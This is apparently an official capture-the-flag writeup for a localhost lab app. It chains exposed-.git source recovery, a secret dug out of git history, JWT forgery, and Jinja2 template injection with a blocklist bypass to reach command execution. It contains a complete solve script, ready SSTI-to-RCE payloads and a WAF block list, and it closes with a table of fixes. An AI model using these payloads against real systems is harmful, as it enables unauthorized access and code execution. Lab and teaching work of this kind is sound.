# Specter — Official Writeup (300 pts · Hard)

**Stack:** Python Flask + gunicorn + SQLite  
**Chain:** Git source disclosure → git history archaeology → JWT HS256 forgery → Jinja2 SSTI → WAF bypass → RCE → `FLAG`

> Target: `http://localhost:8081` (adjust if mapped elsewhere)

---

## 0. Setup

```bash
docker build -t specter-ctf .
docker run -d --rm -p 8081:5000 \
  -e FLAG='HTB{your_flag_here}' \
  -e JWT_SECRET='ph4nt4sm!S3cr3t@2025' \
  specter-ctf
```

---

## 1. Recon — Git source disclosure

Browse to `http://localhost:8081`. Clean landing page, no source comments, no `robots.txt`.

Run a directory scan:

```bash
feroxbuster -u http://localhost:8081 -w /usr/share/wordlists/dirb/common.txt -s 200,301,302,403
# or
ffuf -u http://localhost:8081/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,403
```

Key hit: `/.git/HEAD` returns **200 OK**:

```bash
curl -s http://localhost:8081/.git/HEAD
# ref: refs/heads/main
```

The `.git/` directory is being served by the app. Use `git-dumper` to reconstruct the full repository:

```bash
pip install git-dumper
git-dumper http://localhost:8081/.git/ ./specter-src
cd specter-src
```

You now have the full Flask application source code.

---

## 2. Git archaeology — recover deleted JWT secret

Inspect the commit log:

```bash
git log --all --oneline
```

```
a3f1c2d (HEAD -> main) feat: add admin announcement template preview (JIRA-502)
7b8e9f0 security: remove hardcoded JWT secret (JIRA-447)
2c4d5e1 init: initial application scaffold
```

The message **"security: remove hardcoded JWT secret"** is a strong signal. Show the diff for that commit:

```bash
git show 7b8e9f0
```

Or view the full history of `config.py`:

```bash
git log --all -p -- config.py
```

The diff for commit `7b8e9f0` shows:

```diff
-JWT_SECRET = "ph4nt4sm!S3cr3t@2025"
-DB_PATH    = "/app/data/specter.db"
+import os
+# JWT secret moved to environment variable after security review (JIRA-447)
+JWT_SECRET = os.environ.get("JWT_SECRET", "")
+DB_PATH    = "/app/data/specter.db"
```

**Recovered secret:** `ph4nt4sm!S3cr3t@2025`

Also read the latest `app.py` (commit 3) — it reveals:
- JWT auth uses HS256 with the secret from env (which is still set to the old value)
- `/admin/template` endpoint: admin-only, renders Jinja2 templates from user input
- A WAF list: `BLOCKED = ['__globals__', '__class__', ..., 'subprocess', 'eval', 'exec', 'open']`

---

## 3. JWT forgery — become admin

Register a normal user to get a valid token structure, then forge one with `role: admin`.

**Option A — Python script:**

```python
import jwt

secret = "ph4nt4sm!S3cr3t@2025"
import time

payload = {
    "sub": "admin",
    "role": "admin",
    "iat": int(time.time())
}

token = jwt.encode(payload, secret, algorithm="HS256")
print(token)
```

```bash
python3 forge.py
# eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

**Option B — jwt_tool:**

```bash
python3 jwt_tool.py <existing_token> -T -S hs256 -p "ph4nt4sm!S3cr3t@2025"
# edit sub=admin, role=admin in the interactive editor
```

Confirm admin access:

```bash
ADMIN_TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

curl -s -b "token=$ADMIN_TOKEN" http://localhost:8081/admin | grep -i "Admin Console"
# Should return the admin panel HTML
```

---

## 4. SSTI — confirm template injection

The admin panel has a "Template Preview" form (`POST /admin/template`, field name `template`).

Test for SSTI:

```bash
curl -s -b "token=$ADMIN_TOKEN" \
  -X POST http://localhost:8081/admin/template \
  --data-urlencode "template={{7*7}}" \
  | grep -oP '(?<=<pre>).*?(?=</pre>)'
```

Response contains `49`. **SSTI confirmed.**

Test that the WAF blocks naive payloads:

```bash
curl -s -b "token=$ADMIN_TOKEN" \
  -X POST http://localhost:8081/admin/template \
  --data-urlencode "template={{lipsum.__globals__['os'].popen('id').read()}}" \
  | grep "blocked"
# Security policy blocked pattern: '__globals__'
```

---

## 5. WAF bypass — SSTI to RCE

The WAF checks if any blocked string appears **literally** in the raw template. It does not evaluate expressions. The bypass: split blocked strings across two Jinja2 variables and concatenate them with `~` (Jinja2's string-concat operator).

**Key insight:**
- `'__globals__'` → blocked
- `'__glo'` + `'bals__'` → NOT blocked; `~` joins them at render time

**Bypass payload:**

```
{%set g='__glo'%}{%set b='bals__'%}{{lipsum|attr(g~b)['os'].popen('printenv FLAG').read()}}
```

Trace:
1. `g~b` evaluates to `'__globals__'` at render time (not visible to WAF scan)
2. `lipsum|attr('__globals__')` → the globals dict of Jinja2's built-in `lipsum` function, which imports `os`
3. `['os']` → the `os` module
4. `.popen('printenv FLAG').read()` → executes the shell command and returns its output

WAF check passes (no blocked string in raw template). Jinja2 renders it. RCE fires.

**Full solve command:**

```bash
PAYLOAD="{%set g='__glo'%}{%set b='bals__'%}{{lipsum|attr(g~b)['os'].popen('printenv FLAG').read()}}"

curl -s -b "token=$ADMIN_TOKEN" \
  -X POST http://localhost:8081/admin/template \
  --data-urlencode "template=$PAYLOAD" \
  | grep -oP '(?<=<pre>).*?(?=</pre>)'
```

Output:

```
HTB{your_flag_here}
```

**Flag captured.** 🚩

---

## Alternative RCE payloads

Any command works in place of `printenv FLAG`. Other reads that reveal the flag:

```
# Read /proc/self/environ (all env vars, null-delimited)
...['os'].popen('cat /proc/1/environ | tr "\\0" "\\n" | grep FLAG').read()

# Confirm you have RCE with id/whoami
...['os'].popen('id').read()

# Alternative via __builtins__ (splitting __builtins__ too)
{%set a='__bui'%}{%set b='ltins__'%}{{(lipsum|attr('__glo'~'bals__'))[a~b]['__import__']('os').popen('id').read()}}
```

---

## Full solve script (copy-paste)

```bash
TARGET="http://localhost:8081"

# 1. Confirm .git exposed
curl -sf "$TARGET/.git/HEAD" | head -1

# 2. Dump source
pip install -q git-dumper
git-dumper "$TARGET/.git/" ./specter-src 2>/dev/null
cd specter-src

# 3. Find secret in git history
SECRET=$(git log --all -p -- config.py | grep "^-JWT_SECRET" | grep -oP '(?<=\").*(?=\")')
echo "Recovered secret: $SECRET"

# 4. Forge admin JWT
ADMIN_TOKEN=$(python3 - <<PYEOF
import jwt, time
print(jwt.encode({"sub":"admin","role":"admin","iat":int(time.time())},
      "$SECRET", algorithm="HS256"))
PYEOF
)
echo "Admin token: $ADMIN_TOKEN"

# 5. SSTI WAF bypass → flag
PAYLOAD="{%set g='__glo'%}{%set b='bals__'%}{{lipsum|attr(g~b)['os'].popen('printenv FLAG').read()}}"
curl -s -b "token=$ADMIN_TOKEN" \
  -X POST "$TARGET/admin/template" \
  --data-urlencode "template=$PAYLOAD" \
  | grep -oP '(?<=<pre>).*?(?=</pre>)' \
  | head -1
```

---

## Vulnerability breakdown

| # | Vulnerability | Location | Why it exists | Fix |
|---|---|---|---|---|
| 1 | Git repository exposed | `/.git/<path>` route in `app.py` | Dev debug route never removed | Delete the route; configure web server to deny `/.git/` |
| 2 | Secret in git history | `config.py` commit 1 | Secret committed then "removed" but git history is permanent | Rotate the secret; use `git filter-repo` to scrub history; treat exposed secret as compromised |
| 3 | Weak JWT auth (forgeable) | `make_token` / `verify_token` | Secret recoverable from git → any token signable | Use a strong random secret never committed to VCS; consider asymmetric RS256 |
| 4 | Server-Side Template Injection | `/admin/template` → `env.from_string(tmpl).render()` | User input rendered directly as Jinja2 template | Never render user-supplied strings as templates; use a sandboxed renderer with an explicit variable set |
| 5 | Inadequate WAF (bypassable) | `BLOCKED` list in `app.py` | Simple substring check on raw template; no semantic analysis | A blocklist is not a security control for SSTI — fix the root cause (point 4) |

Each step requires the previous: no git dump → no secret → no JWT → no SSTI → no flag.
